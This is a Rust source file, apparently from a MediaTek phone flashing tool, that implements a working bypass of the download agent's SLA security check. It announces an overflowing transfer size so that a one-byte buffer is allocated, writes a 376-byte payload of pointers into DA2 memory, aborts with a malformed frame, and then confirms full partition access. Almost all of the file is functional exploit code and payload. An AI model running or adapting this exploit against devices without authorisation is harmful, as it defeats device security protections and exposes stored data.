/*
    SPDX-License-Identifier: AGPL-3.0-or-later
*/
//! DA SLA bypass through the `SECURITY-SET-FLASH-POLICY` download size overflow.
//!
//! Older XML DAs allocate the flash-policy buffer with a 32-bit `size + 4`
//! computation. Announcing `size = 0xFFFFFFFD` wraps that to a 1-byte
//! allocation, and the `read_host_file` loop then keeps writing
//! `packet_length` bytes per chunk past the buffer (CVE-2026-68600).
//!
//! We send one crafted chunk and then abort the transfer with a malformed
//! frame header. After the overflow the DA considers the SLA satisfied and
//! the full command set becomes available, which we verify with a plain
//! READ-PARTITION probe.
//!
//! This is only attempted when no signer is available for the DA SLA key.

use std::path::PathBuf;
use std::sync::Mutex;
use std::time::Duration;

use log::{info, warn};
use memchr::memmem;

use crate::Result;
use crate::da::xml::cmd::{
    CMD_DOWNLOAD_FILE, CMD_END, CMD_START, ReadPartition, XmlCmdLifetime, create_cmd,
};
use crate::da::xml::{SecuritySetAllinoneSignature, SecuritySetFlashPolicy, Xml};
use crate::da::{DownloadProtocol, NOOP_PROGRESS};
use crate::port::{MAX_TIMEOUT, MtkPort};
use crate::utils::xml::get_tag;

/// Override for the all-in-one signature file path.
const ALLINONE_ENV: &str = "PENUMBRA_ALLINONE_SIG";
const ALLINONE_DEFAULT: &str = "all-in-one-signature.bin";

/// The size we announce for the SECURITY-SET-FLASH-POLICY download.
/// `0xFFFFFFFD + 4` wraps to 1 in the DA's 32-bit allocator.
const OVERFLOW_SIZE: u64 = 0xFFFF_FFFD;

/// A malformed frame header (bad magic, bogus length) used to abort the
/// download mid-transfer.
const ABORT_FRAME: [u8; 12] =
    [0xEF, 0xEE, 0xEE, 0x1F, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0x7F];

/// Payload written past the undersized allocation.
/// Pointers inside target the MT6993 DA2 image (loaded at 0x80000000).
const OVERFLOW_PAYLOAD: [u8; 376] = [
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x20, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x70, 0x4F, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00, 0x20, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xE0, 0x4F, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00,
    0xC0, 0x92, 0x0B, 0x80, 0x00, 0x00, 0x00, 0x00, 0x7C, 0x30, 0x0A, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x70, 0x4F, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xA0, 0xD9, 0x09, 0x80, 0x00, 0x00, 0x00, 0x00, 0x28, 0x7D, 0x02, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x20, 0x4F, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xD0, 0x4E, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xA0, 0xD9, 0x09, 0x80, 0x00, 0x00, 0x00, 0x00, 0x94, 0x9A, 0x01, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x8C, 0x30, 0x0A, 0x80, 0x00, 0x00, 0x00, 0x00, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x20, 0x4F, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xD0, 0x4E, 0x35, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xC0, 0x92, 0x0B, 0x80, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x92, 0x0B, 0x80, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
];

/// Path explicitly configured through [`set_allinone_signature_path`].
static ALLINONE_PATH: Mutex<Option<PathBuf>> = Mutex::new(None);

/// Sets the path used for the all-in-one signature file. Takes precedence over
/// `PENUMBRA_ALLINONE_SIG` and the `all-in-one-signature.bin` default.
pub fn set_allinone_signature_path(path: impl Into<PathBuf>) {
    if let Ok(mut guard) = ALLINONE_PATH.lock() {
        *guard = Some(path.into());
    }
}

fn signature_path() -> String {
    if let Ok(guard) = ALLINONE_PATH.lock()
        && let Some(path) = guard.as_ref()
    {
        return path.to_string_lossy().into_owned();
    }

    std::env::var(ALLINONE_ENV).unwrap_or_else(|_| ALLINONE_DEFAULT.to_string())
}

fn load_signature() -> Option<(String, Vec<u8>)> {
    let path = signature_path();

    match std::fs::read(&path) {
        Ok(data) if !data.is_empty() => Some((path, data)),
        _ => {
            warn!("[SLA-overflow] {path} not found (override with {ALLINONE_ENV})");
            None
        }
    }
}

/// Attempts to bypass the DA SLA check.
///
/// Returns `Ok(true)` when the bypass worked (full access confirmed by the
/// READ-PARTITION probe), `Ok(false)` otherwise.
pub(super) fn try_bypass<P: MtkPort>(xml: &mut Xml, port: &mut P) -> Result<bool> {
    let Some((path, sig)) = load_signature() else {
        return Ok(false);
    };

    info!("[SLA-overflow] installing all-in-one signature ({} bytes)", sig.len());

    // 1. SECURITY-SET-ALLINONE-SIGNATURE + upload the signature file.
    let allinone = SecuritySetAllinoneSignature::new(path);
    if let Err(e) = xml.send_cmd(port, &allinone) {
        warn!("[SLA-overflow] set all-in-one signature failed: {e}");
        return Ok(false);
    }

    let resp = xml.read_data(port)?;
    let resp_str = String::from_utf8_lossy(&resp).into_owned();
    let command: String = get_tag(&resp_str, "command").unwrap_or_default();
    if command != CMD_DOWNLOAD_FILE {
        warn!("[SLA-overflow] expected CMD:DOWNLOAD-FILE, got: {resp_str}");
        return Ok(false);
    }

    xml.process_download_data(
        port,
        &resp_str,
        sig.len() as u64,
        MAX_TIMEOUT,
        sig.as_slice(),
        NOOP_PROGRESS,
    )?;
    xml.lifetime_ack(port, XmlCmdLifetime::CmdEnd)?;

    // 2. SECURITY-SET-FLASH-POLICY with the overflowing size.
    info!("[SLA-overflow] announcing 0xFFFFFFFD bytes for SEC-POLICY");
    let policy = SecuritySetFlashPolicy::new("Penumbra SLA overflow probe");
    xml.send_cmd(port, &policy)?;

    let resp = xml.read_data(port)?;
    let resp_str = String::from_utf8_lossy(&resp).into_owned();
    let command: String = get_tag(&resp_str, "command").unwrap_or_default();
    if command != CMD_DOWNLOAD_FILE {
        warn!("[SLA-overflow] expected CMD:DOWNLOAD-FILE, got: {resp_str}");
        return Ok(false);
    }

    // Same shape as the regular download loop, but with a bogus size and an
    // abort instead of the next chunk.
    xml.ack(port, None)?;
    xml.ack(port, Some(OVERFLOW_SIZE))?;
    xml.read_ack(port)?;
    xml.ack(port, Some(0))?;
    xml.read_ack(port)?;
    xml.send(port, &OVERFLOW_PAYLOAD)?;
    xml.read_ack(port)?;

    port.write_all(&ABORT_FRAME)?;
    info!("[SLA-overflow] abort frame sent");

    // 3. Let the DA's error path run and drain its output.
    info!("[SLA-overflow] settling 3s (draining DA error-path output)");
    std::thread::sleep(Duration::from_secs(3));

    let previous_timeout = port.get_timeout();
    port.set_timeout(Duration::from_millis(500))?;

    let mut consumed = 0usize;
    loop {
        match xml.read_data(port) {
            Ok(data) => {
                consumed += data.len();
                if memmem::find(&data, CMD_START).is_some()
                    || memmem::find(&data, CMD_END).is_some()
                {
                    let _ = xml.ack(port, None);
                }
            }
            Err(_) => break,
        }
    }

    port.set_timeout(previous_timeout)?;
    info!("[SLA-overflow] settle done — {consumed} bytes of device output consumed");

    // 4. Probe with a plain READ-PARTITION.
    info!("[SLA-overflow] probing with plain READ-PARTITION");
    let probe = create_cmd(&ReadPartition::new("misc", "misc"));
    xml.send(port, probe.as_bytes())?;
    xml.read_ack(port)?;

    let mut buf: Vec<u8> = Vec::new();
    match xml.upload_data(port, 0, &mut buf, NOOP_PROGRESS) {
        Ok(bytes) if bytes > 0 => {
            // Consume the trailing CMD:END so the next command starts cleanly.
            let _ = xml.lifetime_ack(port, XmlCmdLifetime::CmdEnd);
            info!("[SLA-overflow] READ-PARTITION answered with {bytes} bytes — full access");
            Ok(true)
        }
        Ok(_) => {
            warn!("[SLA-overflow] probe failed: no data");
            Ok(false)
        }
        Err(e) => {
            warn!("[SLA-overflow] probe failed: {e}");
            Ok(false)
        }
    }
}
